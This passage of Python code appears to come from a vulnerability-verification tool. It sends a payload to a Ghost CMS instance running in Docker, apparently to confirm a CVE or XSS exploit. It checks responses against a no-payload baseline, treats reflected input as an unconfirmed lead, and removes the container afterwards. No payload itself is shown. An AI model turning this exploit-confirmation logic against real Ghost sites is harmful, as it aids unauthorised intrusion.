            else:
                res.evidence["battery_detail"] = _battery_res.detail

        body, target_url, headers = _build_json_params(
            _param_names, payload, http_method, target_url, headers,
            injectable_param=injectable_param)

        step(f"  ghost: {http_method} {target_url}")
        r = _http_request(http_method.upper(), target_url,
                          data=body, headers=headers, timeout=15)
        res.evidence["status"] = r.status_code
        res.evidence["body_snippet"] = (r.text or "")[:300]
        res.evidence["endpoint"] = target_url

        # Negative-control baseline guard: confirm_string also present on the same endpoint with
        # no payload applied is generic page text, not exploit evidence.
        _static_hit = None
        from .genericverify import _strip_payload_echo as _sp_echo_ghost
        _resp_cmp = (_sp_echo_ghost(r.text or "", confirm_string, target_url, body, headers)
                     if confirm_string else (r.text or ""))
        if r.status_code in (200, 201) and confirm_string and confirm_string in _resp_cmp:
            from .genericverify import _confirm_string_in_baseline
            _static_hit = _confirm_string_in_baseline(
                confirm_string, base_url, endpoint, method=http_method.upper(),
                target_url=target_url)
            if _static_hit:
                res.evidence["not_verified_reason"] = (
                    "confirm_string tambien aparece en la respuesta sin payload (baseline) -- "
                    "contenido generico, no prueba de explotacion")
        if r.status_code in (200, 201):
            if confirm_string and not _static_hit and confirm_string in _resp_cmp:
                res.verified = True
                res.ok = True
                res.confidence = "confirmed"
                res.detail = f"VERIFICADO: '{confirm_string}' en respuesta Ghost"
                step("  ghost: VERIFICADO")
            elif not confirm_string and payload and payload in (r.text or ""):
                res.ok = True
                res.confidence = "probable"
                res.evidence["not_verified_reason"] = (
                    "payload reflejado en la respuesta no es prueba de ejecucion ni de explotacion -- muchos endpoints benignos reflejan el input del atacante (mensajes de error, formularios re-renderizados, busquedas, logs) sin que eso implique que el payload se ejecuto o que la vulnerabilidad es real")
                res.detail = "LEAD (no confirmado): payload reflejado en respuesta"
                step("  ghost: payload reflejado (lead, no confirmado)")
            else:
                res.ok = True
                res.detail = "HTTP 200 — confirm_string no encontrado"
        else:
            res.detail = f"HTTP {r.status_code} — endpoint no accesible"

    except subprocess.CalledProcessError as e:
        res.detail = f"Docker error: {e}"
    except Exception as e:
        res.detail = f"Error: {e}"
    finally:
        try:
            subprocess.run(["docker", "rm", "-f", container],
                           capture_output=True, timeout=10)
            subprocess.run(["docker", "network", "rm", network],
                           capture_output=True, timeout=10)
        except Exception:
            pass

    return res


# Convenience aliases
verify_ghost_xss = verify_ghost_cve
